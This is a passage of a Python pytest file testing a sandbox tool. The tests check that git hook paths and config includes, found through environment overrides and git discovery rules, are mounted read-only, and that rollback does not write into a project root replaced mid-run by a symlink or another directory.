        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str], variable: str) -> None:
    """GIT_OBJECT_DIRECTORY and GIT_COMMON_DIR change which .git git takes, and a git run without
    them (another terminal, an editor) searches as if they were unset: what that search finds is
    kept read-only too. With GIT_OBJECT_DIRECTORY, frontend/.git (no objects) ends pa's search,
    but without it git takes the monorepo's, whose hooksPath is frontend/.hooks. With
    GIT_COMMON_DIR naming an empty directory, frontend/.git is passed over, but without it git
    takes it, and its config includes frontend/inc.gitconfig."""
    _home(tmp_path, monkeypatch)
    mono = (tmp_path / "mono").resolve()
    _git(mono)
    proj = _project(mono / "frontend")
    (proj / ".git" / "refs").mkdir(parents=True)
    (proj / ".git" / "HEAD").write_text("ref: refs/heads/main\n")
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    if variable == "GIT_OBJECT_DIRECTORY":
        (mono / ".git" / "config").write_text("[core]\n\thooksPath = frontend/.hooks\n")
        protected = proj / ".hooks"
        protected.mkdir()
    else:
        (proj / ".git" / "objects").mkdir()
        (proj / ".git" / "config").write_text("[include]\n\tpath = ../inc.gitconfig\n")
        protected = proj / "inc.gitconfig"
        protected.write_text("[user]\n\tname = x\n")
    monkeypatch.setenv(variable, str(elsewhere))
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", protected) > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_discovery_is_followed_with_only_some_overrides(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                        argv: list[str]) -> None:
    """With GIT_COMMON_DIR naming an empty directory and GIT_OBJECT_DIRECTORY set, a .git with
    HEAD and refs but no objects is a git directory only to a git given GIT_OBJECT_DIRECTORY
    alone (pa run --env GIT_OBJECT_DIRECTORY): its config is followed too."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    (proj / ".git" / "refs").mkdir(parents=True)
    (proj / ".git" / "HEAD").write_text("ref: refs/heads/main\n")
    (proj / "repo-config").write_text("[user]\n\tname = x\n")
    (proj / ".git" / "config").symlink_to("../repo-config")
    for name in ("common", "objects"):
        (tmp_path / name).mkdir()
    monkeypatch.setenv("GIT_COMMON_DIR", str(tmp_path / "common"))
    monkeypatch.setenv("GIT_OBJECT_DIRECTORY", str(tmp_path / "objects"))
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "repo-config") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_config_set_in_the_environment_is_followed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                   argv: list[str]) -> None:
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _git(proj)
    (proj / ".hooks").mkdir()
    (proj / ".hooks2").mkdir()
    monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
    monkeypatch.setenv("GIT_CONFIG_KEY_0", "core.hooksPath")
    monkeypatch.setenv("GIT_CONFIG_VALUE_0", ".hooks")
    monkeypatch.setenv("GIT_CONFIG_PARAMETERS", "'core.HooksPath'='.hooks2'")
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    bound = _index(cmd, "--bind", proj)
    for p in (proj / ".hooks", proj / ".hooks2"):
        assert _index(cmd, "--ro-bind", p) > bound, p


def test_git_config_parameters_are_read_as_git_reads_them() -> None:
    parameters = cwd_repository._parameters
    assert parameters("'core.hooksPath'='a b' 'include.path=/x'") == [("core.hooksPath", "a b"),
                                                                       ("include.path", "/x")]
    assert parameters("'k'='it'\\''s'") == [("k", "it's")]
    assert parameters("'bare'") == [("bare", None)]
    with pytest.raises(ValueError):
        parameters("'unterminated")
    assert cwd_repository._canonical_key("Core.HooksPath") == "core.hookspath"
    assert cwd_repository._canonical_key("IncludeIf.GitDir:X.Path") == "includeif.GitDir:X.path"


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_an_optional_hooks_path_is_followed_as_git_reads_it(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                            argv: list[str]) -> None:
    """git drops a leading ":(optional)" from core.hooksPath, so ":(optional).hooks" is .hooks."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text("[core]\n\thooksPath = :(optional).hooks\n")
    (proj / ".hooks").mkdir()
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / ".hooks") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
def test_hooks_path_is_also_relative_to_the_git_directory(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                          argv: list[str]) -> None:
    """The hooks a push into the checkout runs (pre-receive, ...) run in the git directory."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    _repo_with_config(proj).write_text("[core]\n\thooksPath = ../server-hooks\n")
    (proj / "server-hooks").mkdir()
    rc, cmd = _run(monkeypatch, argv, cwd=proj)
    assert rc == 0
    assert _index(cmd, "--ro-bind", proj / "server-hooks") > _index(cmd, "--bind", proj)


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("by", ["link", "directory"])
def test_install_targets_are_not_restored_through_a_replaced_project_root(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str], by: str) -> None:
    """The same for an install target: proj had no node_modules, so rolling it back removes one,
    which must not be the other project's."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    other = _project(tmp_path / "other").resolve()
    (other / "node_modules" / "keep").mkdir(parents=True)
    moved_in = other if by == "link" else proj

    def replace() -> None:
        proj.rename(tmp_path / "proj.old")
        if by == "link":
            proj.symlink_to(other)
        else:
            other.rename(proj)

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=replace)
    assert rc == 1
    assert (moved_in / "node_modules" / "keep").is_dir()


def test_a_replaced_project_root_stops_only_the_restores_below_it(tmp_path: Path) -> None:
    """The pinned project root guards what lies at or below it; a target elsewhere (a venv outside
    the project) is still restored."""
    proj = _project(tmp_path / "proj").resolve()
    venv = (tmp_path / "venvs" / "app").resolve()
    venv.mkdir(parents=True)
    guard = runner_mod._AncestryGuard()
    guard.record(proj / "node_modules", venv)
    guard.pin(proj)
    assert guard.problem(proj / "node_modules") is None
    proj.rename(tmp_path / "proj.old")
    _project(proj)
    assert guard.problem(proj / "node_modules") is not None
    assert guard.problem(proj) is not None
    assert guard.problem(venv) is None


@pytest.mark.parametrize("argv", _COMMANDS, ids=["install", "shell"])
@pytest.mark.parametrize("by", ["link", "directory"])
def test_lock_files_are_not_restored_through_a_replaced_project_root(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, argv: list[str], by: str) -> None:
    """A run that replaces the working directory with a link to another project, or with another
    project's directory under the same name: rolling back must not write the first project's lock
    file into the other one."""
    _home(tmp_path, monkeypatch)
    proj = _project(tmp_path / "proj").resolve()
    (proj / "package-lock.json").write_text('{"mine": true}\n')
    other = _project(tmp_path / "other").resolve()
    (other / "package-lock.json").write_text('{"other": true}\n')
    moved_in = other if by == "link" else proj

    def replace() -> None:
        proj.rename(tmp_path / "proj.old")
        if by == "link":
            proj.symlink_to(other)
        else:
            other.rename(proj)

    rc, _ = _run(monkeypatch, argv, cwd=proj, effect=replace)
    assert rc == 1
    assert (moved_in / "package-lock.json").read_text() == '{"other": true}\n'
